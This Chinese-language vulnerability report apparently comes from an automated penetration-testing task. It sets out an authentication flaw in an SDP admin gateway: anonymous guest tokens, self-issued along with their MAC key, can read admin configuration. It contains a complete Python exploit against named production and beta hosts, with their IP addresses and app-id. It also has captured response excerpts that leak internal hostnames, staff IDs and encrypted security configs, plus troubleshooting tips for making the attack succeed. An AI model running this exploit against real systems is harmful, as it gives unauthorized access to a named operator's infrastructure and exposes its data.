# SDP admin-gateway：匿名自签 guest 令牌 → 非预期读取管理面配置

> 归类 info-expose / low。核心缺陷不是某个接口写漏鉴权，而是**管理网关只用 MAC 头验「身份签名有效」，不验身份是否是 guest**；
> 而 guest 身份由 UC 匿名接口自助签发，签名密钥（mac_key）也在同一响应里给出。于是任意人能造出合法 MAC 头。
> 本条目覆盖两套独立部署：生产 `*.sdp.cn.ndhy.com`（finding#648）与 beta 预发布 `*.beta.101.com`（finding#660），机理同、数据集不同。

## 前置条件
1) 出口 IP 在目标 SDP 数据面准入名单内（实测独立 VPS 出口可直连；企业/平台 CONNECT 代理常 0 字节或 502，属假阴性）。
   必须直连：python `session.trust_env = False`，curl `--noproxy '*'`，并用 `--resolve HOST:443:IP` 钉住真实边缘保 SNI。
2) 需要两个域名（实测值见 asset_target / verified_note）：
   - `UC_HOST`    = `uc-gateway.<sdp-domain>`     —— 签发 session / guest 令牌
   - `ADMIN_HOST` = `admin-gateway.<sdp-domain>` —— 管理 API 网关
3) 请求头 `sdp-app-id` 填目标前端公开常量（从站点前端 JS 或配置接口即可取到，不是凭据）。
4) 不需要任何真实账号、Cookie 或已有 token。

## 鉴权协议要点（复现的关键，按此实现）
```
POST /v1.1/sessions        {"device_id":"<产品/浏览器/uuid>"}
  → 201 {"session_id":"...","session_key":"<8 字节 DES 密钥>","is_normal":true}

POST /v1.1/guest_tokens    {"session_id":"...","device_id":"<b64(DES-ECB-PKCS7(key=session_key, data=device_id 明文))>"}
  → 201 {"account_type":"guest","account_id":"<b64 密文>","access_token":"...",
          "mac_key":"<b64 密文>","mac_algorithm":"hmac-sha-256"}
  · account_id / mac_key 都是同一 session_key 做的 DES-ECB 密文，解出后 mac_key 明文 10 字符

管理网关鉴权头（MAC）：
  Authorization: MAC id="<access_token>",nonce="<毫秒时间戳>:<8位 A-Z0-9>",mac="<b64(HMAC-SHA256(mac_key 明文, nonce\nMETHOD\nPATH\nHOST))>"
  · nonce 每次必须唯一（重放会被拒）
  · PATH 不含 query；HOST 不带协议/端口，且与 Host 头逐字一致
```

## PoC（python3 + requests + pycryptodome）
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""SDP admin-gateway 匿名 guest 令牌 → 读管理配置
用法: UC_HOST=uc-gateway.<sdp-domain> ADMIN_HOST=admin-gateway.<sdp-domain> \
      APP_ID=<前端公开 sdp-app-id> python poc.py
依赖: pip install requests pycryptodome
"""
import base64, hashlib, hmac, os, random, string, time
import requests
from Crypto.Cipher import DES
from Crypto.Util.Padding import pad, unpad

UC_HOST    = os.environ.get("UC_HOST", "uc-gateway.<sdp-domain>")
ADMIN_HOST = os.environ.get("ADMIN_HOST", "admin-gateway.<sdp-domain>")
APP_ID     = os.environ.get("APP_ID", "<前端公开 sdp-app-id 常量>")
DEV        = os.environ.get("DEV", "MwWin10/Chrome120/f450f860-678a-419e-b40d-87d89796a4ea")
SLEEP      = float(os.environ.get("SLEEP", "4"))

S = requests.Session()
S.trust_env = False                      # 必须：不吃系统 http(s)_proxy
S.verify = False
S.headers.update({"User-Agent": "Mozilla/5.0", "sdp-app-id": APP_ID})
requests.packages.urllib3.disable_warnings()

def des_enc(key, data: bytes) -> str:
    return base64.b64encode(DES.new(key.encode()[:8], DES.MODE_ECB).encrypt(pad(data, 8))).decode()

def des_dec(key, b64: str) -> bytes:
    return unpad(DES.new(key.encode()[:8], DES.MODE_ECB).decrypt(base64.b64decode(b64)), 8)

def mac_auth(method, path, host, access_token, mac_key_plain):
    nonce = "%d:%s" % (int(time.time() * 1000),
                       "".join(random.choices(string.ascii_uppercase + string.digits, k=8)))
    sign = "\n".join([nonce, method, path, host])          # nonce \n METHOD \n PATH \n HOST
    mac = base64.b64encode(hmac.new(mac_key_plain.encode(), sign.encode(), hashlib.sha256).digest()).decode()
    return 'MAC id="%s",nonce="%s",mac="%s"' % (access_token, nonce, mac)

def main():
    # 1) 匿名取 session（拿 DES 密钥 session_key）
    r = S.post(f"https://{UC_HOST}/v1.1/sessions", json={"device_id": DEV}, timeout=25)
    print("[1] sessions", r.status_code, r.text[:300]); r.raise_for_status()
    j = r.json(); sid, skey = j["session_id"], j["session_key"]; time.sleep(SLEEP)

    # 2) 匿名签发 guest 令牌（device_id 用 session_key 自加密）
    r = S.post(f"https://{UC_HOST}/v1.1/guest_tokens",
               json={"session_id": sid, "device_id": des_enc(skey, DEV.encode())}, timeout=25)
    print("[2] guest_tokens", r.status_code, r.text[:400]); r.raise_for_status()
    g = r.json()
    acct = des_dec(skey, g["account_id"]).decode(errors="replace")
    mkey = des_dec(skey, g["mac_key"]).decode(errors="replace")
    print("    account_type=%s account_id_plain=%s mac_key_len=%d"
          % (g["account_type"], acct, len(mkey)))
    time.sleep(SLEEP)

    # 3) 阴性对照：不带 Authorization（期望 400 UC/AUTH_INVALID_AUTHORIZATION）
    r = S.get(f"https://{ADMIN_HOST}/v1.1/templates", timeout=25)
    print("[3] no-auth /v1.1/templates", r.status_code, r.text[:200]); time.sleep(SLEEP)

    # 4) 主判据：guest MAC 读管理配置（多端点扩大战果）
    for path in ("/v1.1/templates", "/v1.1/identities", "/v1.1/dictionaries",
                 "/v1.1/third_plat_types", "/v1.1/email/email_type"):
        hdr = mac_auth("GET", path, ADMIN_HOST, g["access_token"], mkey)
        r = S.get(f"https://{ADMIN_HOST}{path}", headers={"Authorization": hdr}, timeout=25)
        print("[4] %s -> %s %dB" % (path, r.status_code, len(r.content)))
        print(r.text[:600]); time.sleep(SLEEP)

    # 5) 通配对照：随机路径带同一 MAC（期望 404 WAF/URI_NOT_FOUND）
    hdr = mac_auth("GET", "/v1.1/zzq_random_base_9f3k", ADMIN_HOST, g["access_token"], mkey)
    r = S.get(f"https://{ADMIN_HOST}/v1.1/zzq_random_base_9f3k",
              headers={"Authorization": hdr}, timeout=25)
    print("[5] random path ->", r.status_code, r.text[:200])

if __name__ == "__main__":
    main()
```

## 本任务实测回显（节选）

### 生产 admin-gateway.sdp.cn.ndhy.com（finding#648）
```
[1] sessions 201 {"session_id":"45d4dc5d-...","session_key":"QPwTqsU1","is_normal":true}
[2] guest_tokens 201 {"account_type":"guest","account_id":"KDNDztL/BbPYAIa44le4XQ==",
                      "access_token":"7F938B20...","mac_key":"yqF2imNScpcqM74886mGWQ==",
                      "mac_algorithm":"hmac-sha-256"}
    account_id_plain=260114077594 mac_key_len=10
[3] no-auth /v1.1/templates 400 {"code":"UC/AUTH_INVALID_AUTHORIZATION","message":"无效的Authorization认证头"}
[4] /v1.1/templates -> 200 8494B
    {"items":[{"template_id":"5ddb9480197cf86472fa91c7","template_type":"ORG_NODE_ADD_IMPORT",
              "template_name":"03-组织内节点新增导入模板v0.4.xlsx","description":"组织内节点新增导入模板",
              "dentry_id":"03990039-cd0c-422e-9418-d08efdc11afc","creator_type":"person",
              "creator_id":260007361618,"is_import":1,"is_default":1}, ...]}   # 共 13 条
[4] /v1.1/third_plat_types -> 200 29206B   # 第三方登录内部 proxy_host 清单
[4] /v1.1/email/email_type  -> 200          # 邮件类型枚举
[5] random path -> 404 {"code":"WAF/URI_NOT_FOUND", ...}
```

### beta 预发布 admin-gateway.beta.101.com（finding#660，2026-11-12 10:06–10:09 +0800）
环境：UC=`uc-gateway.beta.101.com`(101.37.42.196)，ADMIN=`admin-gateway.beta.101.com`(43.132.195.205，上游内网 10.136.24.31)，
`SDP-APP-ID: a33ada46-c6f0-4c9f-9a11-076e29c489c8`。同一 guest 令牌（零真实账号）：
```
/v1.1/templates                         -> 200 9239B
  {"items":[{"template_id":"5fe5a0325b198bad2eacaca2","template_type":"ORG_INST_IMPORT",
             "template_name":"组织和组织机构关系新增导入模板v0.5.xlsx",
             "dentry_id":"50c5e755-cf19-4cad-8fbb-72b87f6a7be7",
             "creator_type":"person","creator_id":260179658913,...}]}
/v1.1/identities                        -> 200 1536B
  {"items":[{"identity_code":"CITY_LEADER","identity_name":"市领导",...},
            {"identity_code":"TEACHER","identity_name":"教师",...}]}
/v1.1/dictionaries                      -> 200 15501B   # 真实业务码表
/v1.1/third_plat_types                  -> 200 39475B   # 93 条 proxy_host：proxy-third-login-vlab / hn-wjt / login.beta.cn.ndhy.com 等内部主机
/v1.1/apps/{app_id}/security/uc-configs?type=web -> 200 9590B   # 跨应用 security_config 密文
```
对照与边界：
```
GET /v1.1/zzq31989rand1  (同 MAC)  -> 404 {"code":"WAF/URI_NOT_FOUND"}      # 排除通配放行
GET /v1.1/institutions             -> 400 {"code":"UC/INVALID_PERMISSION_ACCOUNTTYPE"}   # 租户级数据被封
GET /v1.1/email/email_template     -> 400 UC/INVALID_PERMISSION_ACCOUNTTYPE
GET /v1.1/sms/sms_types            -> 400 UC/INVALID_PERMISSION_ACCOUNTTYPE
```
复现脚本：`/opt/artex/data/tasks/13/i31989/beta_gw.py`，制品 `gw_*.body`（只读 GET，间隔 ≥4.2s）。

## 判据 / 证伪
- 成立：三条件同时满足 —— ① sessions+guest_tokens 匿名 201 且 mac_key 可解；② 带 MAC 的 /v1.1/templates 200 且 items 含真实中文模板名/文档 dentry_id/人员 creator_id；③ 去 Authorization 为 400，随机路径带 MAC 为 404（排除公开端点与通配）。
- 证伪：匿名 guest 令牌请求 /v1.1/templates 返回 401/403 或 items 为空，或 template_id/creator_id 是静态占位值。
- 只读到管理配置与配置密文，未回吐租户/员工业务数据、未取得写权限 → 定级 low，别夸大。
- 注意区分：`/v1.1/institutions`、`email_template`、`sms_types` 这类租户级数据被 `INVALID_PERMISSION_ACCOUNTTYPE` 拦截，说明网关做了部分 account_type 校验，缺口在于「配置类接口未按 account_type 收口」。

## 失败常见原因
- 0 字节 / 挂起：出口 IP 未被准入，或流量走了 CONNECT 代理（必须 trust_env=False / --noproxy '*'）。
- 400 UC/AUTH_INVALID_AUTHORIZATION：没带 Authorization，或 MAC nonce 被复用（每次重新生成）。
- MAC 计算不过：签名串顺序错（必须 nonce\nMETHOD\nPATH\nHOST）；HOST 带端口/协议会失败；PATH 带 query 会失败。
- 401/403：guest 令牌过期，重走 /v1.1/sessions → /v1.1/guest_tokens。
- 404 约 100B「no Route matched」：该 Host 未在 Kong 配置，换已知管理面 Host；带 host_id 的 404 WAF/URI_NOT_FOUND 才是已路由。
- 429/连接重置：请求间隔 ≥4s，guest 签发与读取都别并发。
